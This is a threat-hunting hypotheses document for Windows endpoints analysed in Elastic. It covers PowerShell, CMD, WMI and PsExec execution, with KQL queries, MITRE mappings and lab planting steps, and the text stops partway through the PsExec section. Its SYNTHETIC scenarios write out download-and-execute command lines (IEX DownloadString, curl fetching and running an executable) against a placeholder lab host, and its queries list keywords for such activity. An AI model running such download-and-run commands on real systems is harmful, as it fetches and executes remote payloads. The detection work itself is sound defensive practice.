# CS-06 — Hunting Hypotheses

| Field | Value |
|---|---|
| Card | [P1] CS-06 \| Security hunting scenarios — Arwa |
| Owner | Arwa |
| Priority | P1 |
| Depends on | CS-01 (dependency status: **NOT VERIFIABLE** — see §8) |
| Work location | `detection/hunting-hypotheses.md` |
| Proposed branch | `feature/cs-06-arwa` |
| Target environment | Local Windows + Sysmon + Windows Event Logs, shipped via Elastic Agent / Winlogbeat, analyzed on **Elastic Basic** (Discovery + non-ML detection rules) |
| Status | Draft — ready for peer review |
| Language | English (the earlier Arabic draft is archived in the task bundle; it is not part of the PR) |
| Last updated | 2026-10-22 |

> ⚠️ **Mandatory notice:** every code example and scenario in this file is labelled `SYNTHETIC` — these are lab teaching constructs, not production records. They prove nothing about actual endpoint delivery, prevention, or real Kibana rule execution. The actual verification status is tracked in §8 (Evidence & NOT RUN).

---

## 1. Framework

### 1.1 What counts as a "hypothesis" in this file?

Each hypothesis is built on a mandatory three-part structure. This is what makes it testable instead of being an opinion:

1. **Behavior worth investigating** — a measurable endpoint behavior (who started the process, from which parent, with which command line, under which account).
2. **Event that proves it** — the channel, Event ID, and ECS fields that actually record this behavior, plus the operational prerequisites (audit policies / Sysmon config) required for those events to exist in the first place. If the source is not enabled, the hypothesis cannot be tested no matter how sound it is.
3. **Benign use that resembles it** — the legitimate behavior that will generate almost the same events. Stating it is mandatory because it defines the expected false positives and the safe shape of the query (an allowlist instead of naive matching).

### 1.2 Hypothesis workflow (Audit-first)

```
Draft the hypothesis (this file)
   └─> Enable data sources in Audit mode inside an isolated lab only
         └─> Plant the SYNTHETIC-labelled scenario
               └─> Discovery query in Kibana (Elastic Basic)
                     └─> Evaluate: did the event appear with the expected fields?
                           └─> Yes: promote the hypothesis to a Detection Rule (optional; Basic supports non-ML rules)
                           └─> No: revisit operational prerequisites (audit policy / Sysmon config)
```

**Standing rules applied across this file:**
- The work is local on Elastic Basic only. Every query here is written for Discovery and non-ML rules; features that require Platinum (e.g., ML rules, rule suppression) are out of scope.
- Any "prevention" experiment (AppLocker / Defender ASR / service hardening) runs in an isolated lab only, after Audit mode and a rollback snapshot — see §8 and per-hypothesis lab steps.
- Nothing is enabled on the primary workstation before review.
- No secrets, keys, or raw endpoint logs in Git or Trello.

### 1.3 Elastic channel & field conventions

| Convention | Detail |
|---|---|
| Canonical fields | ECS names (e.g., `process.parent.name`) are used in queries; raw field names (e.g., `winlog.event_data.ServiceFileName`) are listed where no direct mapping exists or for first-pass exploration |
| Event identifier | In Elastic the event ID may appear as `event.code` (string) or `winlog.event_id` (number) depending on the integration and its version — queries below show both where needed; confirm which one is populated in your environment before installing a rule |
| Data streams | With the Elastic Agent Windows integration: `logs-windows.sysmon_operational-*`, `logs-windows.security-*`, `logs-windows.powershell_operational-*`, `logs-windows.system-*`, and WMI-Activity via the WMI-Activity integration (dataset name may vary by version — confirm in your environment). With older Winlogbeat: a single `winlogbeat-*` index |
| Query tooling | KQL for direct paste into Kibana Discovery. Backslashes inside path matchers need escaping (written as `*\\Users\\*`); try queries in Discover before promoting them to rules |

### 1.4 Hypothesis index

| ID | Title | Primary MITRE | Section |
|---|---|---|---|
| H-01 | PowerShell — suspicious use vs benign use | T1059.001 | §2 |
| H-02 | CMD from an unusual parent | T1059.003 (+T1134.004) | §3 |
| H-03 | Process execution via WMI + WMIC-vs-activity distinction | T1047 (+T1546.003) | §4 |
| H-04 | PsExec / unusual service installation | T1569.002 (+T1543.003) | §5 |

---

## 2. H-01 — PowerShell: suspicious use vs benign use

### 2.1 Hypothesis (one line)

> If a PowerShell process (`powershell.exe` or `pwsh.exe`) starts from an unusual parent (Office, a Windows script host, mshta, rundll32), or its command line contains hidden-execution / remote-payload patterns (`-enc`, `-w hidden`, `DownloadString`, `FromBase64String`, `IEX`), the behavior is worth investigating even when the surrounding context looks ordinary.

### 2.2 Behavior worth investigating

- **Unusual origin:** `powershell.exe` whose `process.parent.name` is one of: `winword.exe`, `excel.exe`, `outlook.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe`, `regsvr32.exe` — the classic chain for executing a payload after a document or file is opened.
- **Concealment indicators in the command line:** `-w hidden` / `-WindowStyle Hidden`, `-nop` / `-NoProfile`, `-enc` / `-EncodedCommand`, `-noni`.
- **Remote-loading indicators:** `DownloadString`, `DownloadFile`, `Invoke-WebRequest`, `Net.WebClient`, `IEX` / `Invoke-Expression` — especially combined in the same chain.
- **Suspicious script content in 4104:** string de-obfuscation, `Add-Type`, stealth-related registry access, or any attempt to weaken logging (e.g., modifying `HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell`).
- **Execution from a temporary path:** the executed script resides under `C:\Users\*\AppData\Local\Temp`, `C:\Users\Public`, or Downloads.

### 2.3 Event that proves it — channels & event IDs

| Channel | Event ID | Operational prerequisite | What it proves for this hypothesis |
|---|---|---|---|
| `Microsoft-Windows-Sysmon/Operational` | **1** (ProcessCreate) | Sysmon installed with a baseline config | Full process detail: `Image`, `CommandLine`, `ParentImage`, `ParentCommandLine`, `User`, `Hashes` — the most precise source |
| `Security` | **4688** (A new process has been created) | Enable **Audit Process Creation** (Detailed Tracking) + GPO "Include command line in process creation events" | Process creation with `Creator Process Name` and `Process Command Line` — the fallback when Sysmon is absent |
| `Microsoft-Windows-PowerShell/Operational` | **4104** (Script Block Logging) | **Not enabled by default** — enable via GPO/Registry (`EnableScriptBlockLogging`) | The actual script content that executed; large scripts are split across multiple 4104 events (`MessageNumber`/`MessageTotal`) — mind the reassembly |
| `Microsoft-Windows-PowerShell/Operational` | **4103** (Module Logging) | Requires Module Logging via GPO | cmdlet invocations from sensitive modules — a supporting layer |
| `Windows PowerShell` (classic) | **400** | Enabled by default | Engine start with `EngineVersion`, `HostName`, `HostApplication` — useful run context |
| `Microsoft-Windows-Sysmon/Operational` | **3** (Network Connect) | Enable the event in config | Outbound connection from `powershell.exe` — proves actual download/exfil |

> **Verification note:** the default-off state of 4104 is documented by the official Microsoft page `about_Logging_Windows` (source §9). This is a hard prerequisite for testing the hypothesis in the lab.

### 2.4 Expected ECS fields

| Field | Source | Role in this hypothesis |
|---|---|---|
| `process.name` | Sysmon 1 / 4688 | `powershell.exe` or `pwsh.exe` |
| `process.command_line` | Sysmon 1 / 4688 (after include-command-line is enabled) | `-enc`, `-w hidden`, `DownloadString`… patterns |
| `process.parent.name` | Sysmon 1 / 4688 (`Creator Process Name`) | The unusual parent |
| `process.parent.command_line` | Sysmon 1 | Parent context (e.g., a macro leading to a cmd command) |
| `process.executable` | Sysmon 1 | Full path (catches `powershell` from a non-standard location) |
| `process.hash.sha256` | Sysmon 1 | Binary triage / allowlisting |
| `user.name`, `user.domain` | Sysmon 1 / 4688 | Who executed |
| `host.name` | All events | Tie the hypothesis to a machine |
| `winlog.channel`, `winlog.event_id` / `event.code` | All events | Channel and event narrowing |
| `powershell.file.script_block_text` (or `winlog.event_data.ScriptBlockText`, depending on integration version) | 4104 | Match script content |
| `file.path` (from `winlog.event_data.Path`/`ScriptBlockPath` in 4104) | 4104 | Path of the executed script |

### 2.5 Benign look-alikes

| Benign use | Why it resembles the threat | How to distinguish |
|---|---|---|
| Admin opening PowerShell manually | Parent will be `explorer.exe` or `WindowsTerminal.exe` | Known parent + interactive command line with no concealment patterns |
| Task Scheduler maintenance scripts | Parent is `svchost.exe` (no direct user context) | Known service account + `file.path` in an official scripts folder |
| SCCM / ConfigMgr (CcmExec) health scripts | Launches PowerShell and pulls script content | CcmExec patterns + corporate path |
| Chocolatey / package managers | Downloads and runs scripts from the internet | Known paths (`C:\ProgramData\chocolatey`) + centrally managed |
| Developer machines (VS Code / pwsh profiles) | `pwsh` with long command lines | Known developer asset list (asset inventory) |
| Windows Defender / MDM remediation scripts | 4104 with system script content | `Path` under `Program Files\Windows Defender` or signed publisher |

### 2.6 Side-by-side scenario — `SYNTHETIC` (lab only)

**Suspicious (planted manually in the lab):**

```
[SYNTHETIC — teaching example, not a real record]
winword.exe (macro-enabled document — simulated with a test docm or a simulated parent)
   └─> cmd.exe /c "powershell.exe -nop -w hidden -enc <BASE64>"
         └─> powershell.exe -enc ...
               └─> 4104: Invoke-Expression (New-Object Net.WebClient).DownloadString('http://<LAB-IP>/stage2.ps1')
                     └─> Sysmon 3: outbound connection from powershell.exe to <LAB-IP>:8080
```

Canonical planting command inside the isolated lab (`SYNTHETIC` — no external network):

```powershell
# SYNTHETIC: lab-only. Simulates a "suspicious command line" without any real payload
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output 'CS-06 LAB TEST'"))
Start-Process -FilePath "cmd.exe" -ArgumentList "/c powershell.exe -nop -w hidden -enc $enc"
# Expected: Sysmon 1 (cmd.exe then powershell.exe) + 4104 with the script content
```

**Benign (comparison):**

```
[SYNTHETIC — teaching comparison]
explorer.exe └─> powershell.exe -NoExit -Command "Get-ChildItem C:\Reports"
svchost.exe (Task Scheduler) └─> powershell.exe -File "C:\Scripts\DailyReport.ps1"
```

**What separates the two?** The suspicious case stacks: an out-of-allowlist parent + concealment patterns + remote loading. The benign case fails at least one of these tests. **No single indicator is sufficient** — the decision comes from indicator stacking.

### 2.7 Elastic queries (KQL — Discovery on Basic)

```text
# Q1: PowerShell from an unusual parent (Sysmon)
event.dataset:"windows.sysmon_operational" and event.code:"1"
  and process.name:(powershell.exe or pwsh.exe)
  and process.parent.name:(winword.exe or excel.exe or outlook.exe or wscript.exe or cscript.exe or mshta.exe or rundll32.exe or regsvr32.exe)

# Q2: concealment / remote-load patterns in the command line (Sysmon)
event.dataset:"windows.sysmon_operational" and event.code:"1"
  and process.name:(powershell.exe or pwsh.exe)
  and process.command_line:(*-enc* or *-w\ hidden* or *-noni* or *-nop* or *FromBase64String* or *DownloadString* or *Invoke-Expression*)

# Q3: suspicious script content (4104 — after enabling Script Block Logging)
event.dataset:"windows.powershell_operational" and event.code:"4104"
  and powershell.file.script_block_text:(*DownloadString* or *FromBase64String* or *Invoke-Expression* or *Win32_Process* or *Start-Process*)

# Q4 (older Winlogbeat equivalent of Q3):
winlog.channel:"Microsoft-Windows-PowerShell/Operational" and winlog.event_id:4104
  and winlog.event_data.ScriptBlockText:(*DownloadString* or *Invoke-Expression*)
```

> The queries above are **draft formulas and were not executed** at this stage (no live stack is attached to the preparation session) — see §8. Run them first in Discover with a wide time range, and adjust `event.dataset` to the actual data stream names in your deployment.

### 2.8 MITRE mapping

| ID | Name | Tactic | Relation to the hypothesis | Verification |
|---|---|---|---|---|
| T1059.001 | PowerShell | Execution | Core hypothesis | VERIFIED vs attack.mitre.org/techniques/T1059/001 (2026-10-22) |
| T1134.004 | Parent PID Spoofing | Privilege Escalation / Stealth | A plausible cause of a "benign-looking" fake parent — corrupts the analysis | VERIFIED vs attack.mitre.org/techniques/T1134/004 (2026-10-22) |

> Note from the MITRE source for T1134.004 (detection strategy DET0489): spoofing produces an **implausible lineage** detectable by matching `4688 Creator Process ID/Name` against Sysmon `ParentProcessGuid` — an important review point when interpreting H-02 results.

### 2.9 False positives & noise control

| Noise source | Impact | Control |
|---|---|---|
| SCCM/Intune/MDM scripts | Heavy 4104 volume + PowerShell from system accounts | Per-host / per-service-account allowlist |
| Developer tooling on dev machines | `-nop`, `IEX` in legitimate development | Exclude the known developer device list (asset inventory) |
| `-nop` patterns from official maintenance tasks | False positives on Q2 | Correlate `file.path` with official folders + publisher |
| Split 4104 events (`MessageNumber` > 1) | Partial matches slip through Q3 | Group by `ScriptBlockId` before judging |

**Tuning principle:** start at highest confidence (Q1 with an unusual parent); add Q2/Q3 as exploratory searches — not alert rules — until a week of Audit-mode operation proves their noise level.

### 2.10 Lab verification steps (Audit-first + Rollback)

1. **Rollback copy before any change:** `auditpol /backup /file:C:\LabBaseline\auditpol-before.csv` and `reg export "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" C:\LabBaseline\audit-cmdline-before.reg`
2. Enable Audit Process Creation: `auditpol /set /subcategory:"Process Creation" /success:enable`
3. Enable command-line inclusion (local GPO: Administrative Templates\System\Audit Process Creation\Include command line…) — or the equivalent registry value, documenting before/after with `reg query`.
4. Enable Script Block Logging: GPO "Turn on PowerShell Script Block Logging" or `reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1`
5. Install Sysmon with a baseline config (SwiftOnSecurity-style minimum config), keeping a copy of the config.
6. Execute §2.6 (both cases), then verify in Discover using Q1–Q4 and confirm the fields in §2.4 are actually populated.
7. **Rollback:** restore the files from step 1, remove Sysmon if decided — record the outcome in the EVIDENCE_LOG.

---

## 3. H-02 — CMD from an unusual parent

### 3.1 Hypothesis (one line)

> If `cmd.exe` starts from a parent outside the expected list for this device type (Office, wscript/cscript, mshta, rundll32, orphans), the behavior is worth investigating — because legitimate CMD cases are few and well known, and any deviation is either payload execution or an attempt to hide the execution chain.

### 3.2 Behavior worth investigating

- `cmd.exe` whose parent is one of: `winword.exe`, `excel.exe`, `outlook.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe`, `regsvr32.exe`.
- `cmd.exe` launched by a process that has already exited by the time the event is recorded (orphan — hints at spoofing or self-deleting loaders).
- `cmd.exe` command line containing chained execution (`&`) mixing kill-tools / task creation / file downloads.
- **Cross-source mismatch:** Sysmon `ParentImage` disagrees with `4688 Creator Process Name` — a strong T1134.004 (Parent PID Spoofing) indicator.

### 3.3 Event that proves it — channels & event IDs

| Channel | Event ID | Operational prerequisite | What it proves for this hypothesis |
|---|---|---|---|
| `Microsoft-Windows-Sysmon/Operational` | **1** (ProcessCreate) | Sysmon installed | `Image`, `CommandLine`, `ParentImage`, `ParentCommandLine`, `User` — primary source |
| `Security` | **4688** | Audit Process Creation + include command line | `Creator Process Name` + `Creator Process ID` — required for cross-matching against Sysmon (PPID spoofing detection) |

> There is no "CMD-specific" Event ID — the hypothesis rests on the **parent-child relationship** inside process-creation events, which is exactly why 4688 should be enabled even when Sysmon is present (both give independent views).

### 3.4 Expected ECS fields

| Field | Source | Role |
|---|---|---|
| `process.name` | Sysmon 1 / 4688 | `cmd.exe` |
| `process.parent.name` / `process.parent.executable` | Sysmon 1 / 4688 | Core of the hypothesis (parent list) |
| `process.parent.command_line` | Sysmon 1 | Parent context |
| `process.command_line` | Sysmon 1 / 4688 | Commands executed inside cmd |
| `user.name`, `user.domain`, `host.name` | Sysmon 1 / 4688 | Execution context |
| `winlog.event_id` / `event.code` | All events | Narrowing |
| (anti-spoofing depth) `process.entity_id` and raw GUIDs (`ProcessGuid`, `ParentProcessGuid` in `winlog.event_data`) | Sysmon 1 | Lineage chaining across events |

### 3.5 Benign look-alikes

| Benign use | Why it resembles | How to distinguish |
|---|---|---|
| User opens CMD manually | Parent = `explorer.exe` | Parent in the default allowlist + interactive |
| Batch jobs from Task Scheduler | Parent = `svchost.exe` (netsvcs) | Known task name/account + stable repeated command line |
| Installers (MSI custom actions) | Parent = `msiexec.exe` | Temporally bound to a documented installation |
| Legitimate RMM/SCCM batch agents | Launch cmd with chained commands | Allowlist by path + host |
| GPO logon scripts | May appear from `userinit.exe` or wscript | Stable and repeated in a fixed form |

### 3.6 Side-by-side scenario — `SYNTHETIC` (lab only)

**Suspicious:**

```
[SYNTHETIC — teaching example]
wscript.exe C:\Users\Public\invoice.js        (planted: a simple JS that launches cmd)
   └─> cmd.exe /c "curl -o C:\Users\Public\s.exe http://<LAB-IP>/s.exe & C:\Users\Public\s.exe"
         (Sysmon 1: ParentImage=...\wscript.exe, Image=...\cmd.exe)
```

**Benign:**

```
[SYNTHETIC — teaching comparison]
explorer.exe └─> cmd.exe (manual open)
svchost.exe (Task Scheduler) └─> cmd.exe /c C:\Windows\Temp\NightlyCleanup.bat (documented admin job)
```

### 3.7 Elastic queries (KQL — Discovery on Basic)

```text
# Q1: cmd.exe from a parent outside the starter list (edit the list per device inventory)
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.name:"cmd.exe"
  and not process.parent.name:(explorer.exe or cmd.exe or conhost.exe or svchost.exe or services.exe
      or msiexec.exe or userinit.exe or taskeng.exe or wsmprovhost.exe or winrm.exe or CcmExec.exe)

# Q2: same idea via 4688 (environments without Sysmon)
event.dataset:"windows.security" and event.code:"4688" and process.name:"cmd.exe"
  and not process.parent.name:(explorer.exe or cmd.exe or svchost.exe or msiexec.exe or userinit.exe)

# Q3: suspicious command chaining inside cmd
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.name:"cmd.exe"
  and process.command_line:(*&* and (*curl* or *certutil* or *schtasks* or *reg add* or *net user*))
```

> Q1 is a "parent deny-list" design — fine for exploration, but a week of real noise measurement on the target sample is required before promoting it to a rule and converting it into a precise allowlist.

### 3.8 MITRE mapping

| ID | Name | Tactic | Relation to the hypothesis | Verification |
|---|---|---|---|---|
| T1059.003 | Windows Command Shell | Execution | Core hypothesis — MITRE's DET0202 detection strategy explicitly focuses on cmd.exe parent-child relationships | VERIFIED vs attack.mitre.org/techniques/T1059/003 (2026-10-22) |
| T1134.004 | Parent PID Spoofing | Privilege Escalation / Stealth | The alternative explanation for a weird parent — detected by matching 4688 against Sysmon | VERIFIED vs attack.mitre.org/techniques/T1134/004 (2026-10-22) |

### 3.9 False positives & noise control

| Noise source | Impact | Control |
|---|---|---|
| Many Task Scheduler jobs from svchost | Very high noise in Q1 if svchost is excluded | Keep svchost in the list + watch the child command line separately |
| Frequent software installs on user machines | cmd from msiexec | Time-bound exclusion during installation windows |
| Legitimate RMM tools | Genuinely unusual parents | Corporate allowlist per approved tool |
| Windows servicing (TrustedInstaller/TiWorker) | Nested service processes | Exclude known service accounts |

### 3.10 Lab verification steps (Audit-first + Rollback)

1. Same as §2.10 steps 1–2 and 5 (baseline + Process Creation + Sysmon).
2. Plant the suspicious `SYNTHETIC` case (a simple `invoice.js`: `var s = new ActiveXObject("WScript.Shell"); s.Run("cmd /c whoami > C:\\Users\\Public\\cs06test.txt");`) then the benign case.
3. Verify in Discover with Q1–Q3; confirm `process.parent.name` = `wscript.exe` in the suspicious case.
4. (Optional advanced) Try PPID spoofing in the lab with a known educational tool — **isolated VM only** — and compare 4688 vs Sysmon as in §3.2.
5. Rollback as in §2.10, documenting every before/after value.

---
## 4. H-03 — Process execution via WMI + distinguishing WMIC (the utility) from WMI activity

### 4.1 Hypothesis (one line)

> If a process starts from `WmiPrvSE.exe` (the WMI provider host), or `wmic.exe` is used with `process call create`, or a permanent WMI subscription is registered (event filter/consumer/binding), this is WMI-based execution worth investigating — provided the heavily-WMI-using legitimate management tools are excluded.

### 4.2 ⚠️ Distinguishing WMIC (the utility) from WMI activity (standalone acceptance item)

This is the most important conceptual point in the hypothesis, and PR reviewers are expected to verify it:

- **`wmic.exe` is only one client** of WMI — an old command-line interface. The actual process creation is performed by the provider inside `WmiPrvSE.exe`, not by wmic itself.
- **The same child process is created by other clients with zero trace of wmic.exe:**
  - PowerShell: `Invoke-CimMethod -ClassName Win32_Process -MethodName Create` (or the legacy `Get-WmiObject`)
  - .NET: `System.Management` APIs
  - VBS/JS: `GetObject("winmgmts:...")` via wscript/cscript
  - Remote tools via DCOM/RPC directly
- **Practical consequence:** any hunt that watches `wmic.exe` only has a **large blind spot**. For that reason the queries below stack four layers: (1) the wmic process itself, (2) any child of `WmiPrvSE.exe`, (3) WMI-Activity operational events, (4) permanent WMI subscriptions.
- **Versioning note:** WMIC is deprecated and is being removed from recent Windows versions (feature-on-demand) — so the absence of wmic.exe from a device does not mean WMI activity is absent; it means the adversary is using newer clients.
- **Bottom line:** under ATT&CK, coverage falls under **T1047** for all forms, while wmic.exe as a tool is just one of its data sources.

### 4.3 Behavior worth investigating

1. **Unusual child of WmiPrvSE.exe:** any process whose parent is `C:\Windows\System32\wbem\WmiPrvSE.exe` outside the known management tools.
2. **wmic creating a process:** `wmic.exe process call create ...` (especially with `/node:` for remote execution).
3. **Permanent subscription (persistence):** registration of `__EventFilter` + `__EventConsumer` (especially `CommandLineEventConsumer`) + the binding between them.
4. **Remote WMI:** WMI-Activity events indicating a `ClientMachine` different from the local host, or complex queries against sensitive namespaces.

### 4.4 Event that proves it — channels & event IDs

| Channel | Event ID | Operational prerequisite | What it proves for this hypothesis |
|---|---|---|---|
| `Microsoft-Windows-Sysmon/Operational` | **1** (ProcessCreate) | Sysmon | The child of WmiPrvSE.exe in full detail (`ParentImage` = wbem\WmiPrvSE.exe) — and the creation of `wmic.exe` itself with its command line |
| `Microsoft-Windows-Sysmon/Operational` | **19** (WmiEventFilter) | Sysmon config includes WMI events | Registration of a permanent subscription filter |
| `Microsoft-Windows-Sysmon/Operational` | **20** (WmiEventConsumer) | Same | Registration of a consumer (e.g., `CommandLineEventConsumer`) |
| `Microsoft-Windows-Sysmon/Operational` | **21** (WmiEventConsumerToFilter) | Same | Binding consumer to filter — the subscription completes |
| `Microsoft-Windows-WMI-Activity/Operational` | **5861** | Enabled by default | WMI operations, including **permanent consumer registration** — carries `ClientProcessId` and `ClientMachine` |
| `Microsoft-Windows-WMI-Activity/Operational` | **5857 / 5858** | Enabled by default | Start/failure of WMI operations — client context (User, ClientProcessId) |
| `Security` | **4688** | Audit Process Creation | The child process creation from the Windows perspective (Creator Process Name = WmiPrvSE.exe) |

> Verification sources: the official Sysmon pages (Event IDs 19–21 record WMI filter/consumer/binding) and Red Canary's documentation of 5861's reliability for permanent subscriptions — see §9.

### 4.5 Expected ECS fields

| Field | Source | Role |
|---|---|---|
| `process.parent.name` / `process.parent.executable` | Sysmon 1 | `WmiPrvSE.exe` — heart of the hypothesis |
| `process.parent.command_line` | Sysmon 1 | Provider host context |
| `process.name`, `process.command_line` | Sysmon 1 / 4688 | The executed child + the wmic command |
| `process.entity_id` and raw GUIDs (`ProcessGuid`/`ParentProcessGuid`) | Sysmon 1 | Execution-chain linking |
| `winlog.event_data.ClientProcessId` | WMI-Activity 5857/5858/5861 | Ties the WMI operation to the actual client process (opens the whole tree) |
| `winlog.event_data.ClientMachine` | WMI-Activity 5861 | Detects remote WMI |
| `user.name`, `host.name` | All events | Execution context |
| `winlog.event_id` / `event.code` | All events | Narrowing |

### 4.6 Benign look-alikes

| Benign use | Why it resembles | How to distinguish |
|---|---|---|
| SCCM/ConfigMgr (CcmExec) and inventory agents | Routinely creates processes via WMI | Allowlist ClientProcessId = CcmExec + periodic timing |
| Monitoring/inventory tools (SCOM, inventory agents, backup) | WMI queries and sometimes execution | Stable repeated command line + official Program Files paths |
| Event Viewer / system management | WmiPrvSE spawns helpers (`unsecapp.exe`) | Known binary names within the allowlist |
| Legacy admin scripts using wmic | wmic process **query** (without create) | Match `process call create` specifically, not any wmic use |
| Hardware vendors (Dell/HP agents) | WMI-based management | Publisher + official path |

### 4.7 Side-by-side scenario — `SYNTHETIC` (lab only)

**Suspicious — via wmic:**

```powershell
# SYNTHETIC: lab-only — do not run on a primary machine
wmic.exe process call create "cmd.exe /c whoami > C:\Users\Public\cs06_wmi.txt"
```

**Suspicious — same action from PowerShell without wmic (demonstrates the blind spot):**

```powershell
# SYNTHETIC: lab-only — no trace of wmic.exe at all
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "cmd.exe /c whoami > C:\Users\Public\cs06_cim.txt"}
```

**Expected observation in both cases (nearly identical):**

```
[SYNTHETIC]
Sysmon 1: ParentImage=C:\Windows\system32\wbem\WmiPrvSE.exe, Image=...\cmd.exe, CommandLine=cmd.exe /c whoami > ...
WMI-Activity 5857/5861: ClientProcessId=<PID of the wmic or PowerShell process>
```

**Benign:**

```
[SYNTHETIC]
CcmExec.exe (SCCM) ──WMI──> WmiPrvSE.exe └─> health-check script with a fixed, repeated command
```

### 4.8 Elastic queries (KQL — Discovery on Basic)

```text
# Q1: any child of WmiPrvSE (the most important layer — covers every WMI client)
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.parent.name:"WmiPrvSE.exe"

# Q2: wmic used to create processes
event.dataset:"windows.sysmon_operational" and event.code:"1" and process.name:"wmic.exe"
  and process.command_line:(*process*call*create* or */node*)

# Q3: permanent WMI subscription (Sysmon WMI events)
event.dataset:"windows.sysmon_operational" and event.code:(19 or 20 or 21)

# Q4: consumer registration via WMI-Activity 5861
event.dataset:"windows.wmi_activity" and winlog.event_id:5861

# Q5: remote WMI — client from another host (read winlog.event_data.ClientMachine)
event.dataset:"windows.wmi_activity" and winlog.event_id:(5857 or 5861)
  and not winlog.event_data.ClientMachine:<THIS-HOST-FQDN>
```

> The dataset name for the WMI-Activity channel varies between integration versions (`windows.wmi_activity` or a unified winlogbeat index) — confirm it in your environment before installing as a rule.

### 4.9 MITRE mapping

| ID | Name | Tactic | Relation to the hypothesis | Verification |
|---|---|---|---|---|
| T1047 | Windows Management Instrumentation | Execution | Core hypothesis (wmic + every WMI client + execution) | VERIFIED vs attack.mitre.org/techniques/T1047 (2026-10-22) |
| T1546.003 | WMI Event Subscription | Persistence / Privilege Escalation | Permanent subscriptions (Sysmon 19–21 / 5861) | VERIFIED vs attack.mitre.org/techniques/T1546/003 (2026-10-22) |

### 4.10 False positives & noise control

| Noise source | Impact | Control |
|---|---|---|
| SCCM/SCOM client actions | Very frequent WmiPrvSE children in enterprise fleets | Allowlist by name + command line + account |
| AV/EDR periodic WMI scanning | Dense 5857/5861 | Exclude security service accounts |
| Event Viewer and admin tools | Known children (unsecapp) | Name allowlist |
| Legacy wmic admin scripts | Q2 catches any legitimate `call create` | One week of measurement before promoting Q2 to a rule |

### 4.11 Lab verification steps (Audit-first + Rollback)

1. Baseline as in §2.10 + a Sysmon config enabling WMI events (19–21).
2. Execute §4.7 (both the wmic and CIM cases) in the isolated lab.
3. Verify: Q1 must catch cmd.exe in **both** cases — a practical proof of the blind-spot problem (wmic.exe itself appeared only in the first case).
4. (Optional, higher risk) Plant then immediately remove a simple permanent `SYNTHETIC` subscription — **mandatory VM snapshot first**, and record the subscription ID as proof of removal.
5. Rollback and document.

---

## 5. H-04 — PsExec / unusual service installation

### 5.1 Hypothesis (one line)

> If a new service is registered (7045/4697) with an executable path outside official folders or without a signature, or `PSEXESVC.exe` appears on a host, or `services.exe` launches a binary recently written to a user-writable path — the behavior is worth investigating, because service installation in normal operation is limited and predictable, and PsExec specifically installs a temporary service as a fixed side effect.

### 5.2 Behavior worth investigating

- A new service whose path is under `C:\Users\*`, `C:\Windows\Temp`, `C:\Users\Public`, `AppData`, or a look-alike path with mangled characters.
- A service running as `LocalSystem` with `Auto` start and an unsigned binary.
- `PSEXESVC.exe` (or named copies such as `PSEXESVC-<n>.exe`) — the PsExec footprint on the target.
- A service binary written to disk moments before execution (Sysmon 11) and launched from `services.exe` — the classic remote-install pattern (write to ADMIN$, then create the service).

### 5.3 Event that proves it — channels & event IDs

| Channel | Event ID | Operational prerequisite | What it proves for this hypothesis |
|---|---|---|---|
| `System` | **7045** (A new service was installed) | **Automatic** — emitted by the Service Control Manager, no audit policy needed | Name, path (`ServiceFileName`), type, start mode, account — the cheapest and broadest source |
| `Security` | **4697** (A service was installed in the system) | Enable **Audit Security System Extension** (Success) | The same data as 7045 **plus who installed it** (`SubjectUserSid/Name/LogonId`) — essential for the investigation |
| `Microsoft-Windows-Sysmon/Operational` | **1** | Sysmon | Creation of `PSEXESVC.exe` (and any service binary); `ParentImage` for processes launched by `services.exe` |
| `Microsoft-Windows-Sysmon/Operational` | **3** | Enabled in config | Inbound/outbound SMB (445) associated with PsExec use |
| `Microsoft-Windows-Sysmon/Operational` | **11** (FileCreate) | Enabled in config | The service binary being written before installation |

> **Verification note:** enabling 4697 is documented by the Microsoft page "Audit Security System Extension", which explicitly names 4697 as the main reason for recommending Success auditing in that subcategory (§9). Event 7045 works with no extra enablement — always start there.

### 5.4 Expected ECS fields

| Field | Source | Role |
|---|---|---|
| `event.code` / `winlog.event_id` | System/Security | `7045` or `4697` |
| `winlog.event_data.ServiceName` | 7045/4697 | Service name (catches PsExec temporary services) |
| `winlog.event_data.ServiceFileName` | 7045/4697 | Binary path — core of the hypothesis queries |
| `winlog.event_data.ServiceAccount` / `StartType` / `ServiceType` | 7045/4697 | LocalSystem + Auto = highest priority |
| `service.name` | ECS mapping in some Windows integrations | ECS alternative to ServiceName — confirm in your environment |
| `process.name`, `process.executable` | Sysmon 1 | `PSEXESVC.exe` or the service binary |
| `process.parent.name` | Sysmon 1 | `services.exe` (service-launched processes) |
| `user.name` (Subject) | 4697 | Who installed the service |
| `file.path` | Sysmon 11 | Binary written before installation |
| `host.name` | All events | Spread scope (one host = lower risk than a fleet-wide pattern) |

### 5.5 Benign look-alikes

| Benign use | Why it resembles | How to distinguish |
|---|---|---|
| Software/driver installation | 7045 fires for every new service/driver | DriverStore/Program Files path + signed publisher + known install window |
| Security/monitoring agents (EDR, backup, RMM) | LocalSystem services with odd-looking command lines | Allowlist by name + path + signature |
| SCCM client push / remote admin tools | Use PsExec or similar temporary services | Approved management-source list (which host did 4697 come from?) |
| Windows updates | Temporary services during servicing | ServiceStartType usually OnDemand + known timing |
| Legitimate IT use of PsExec | Exactly the same PSEXESVC footprint | Approved IT host/account list — and per policy: replace PsExec with a documented tool |

### 5.6 Side-by-side scenario — `SYNTHETIC` (lab only)

**Suspicious — PsExec:**

```powershell
# SYNTHETIC: lab-only — between two isolated lab machines
psexec.exe \\LAB-PC2 -s cmd.exe
# Expected on LAB-PC2:
#   7045/4697: ServiceName=PSEXESVC, ServiceFileName=C:\Windows\PSEXESVC.exe
#   Sysmon 1: services.exe └─> PSEXESVC.exe └─> cmd.exe
```

**Suspicious — service installed to a user-writable path (no PsExec):**

```powershell
# SYNTHETIC: lab-only — a simple dummy binary as an example
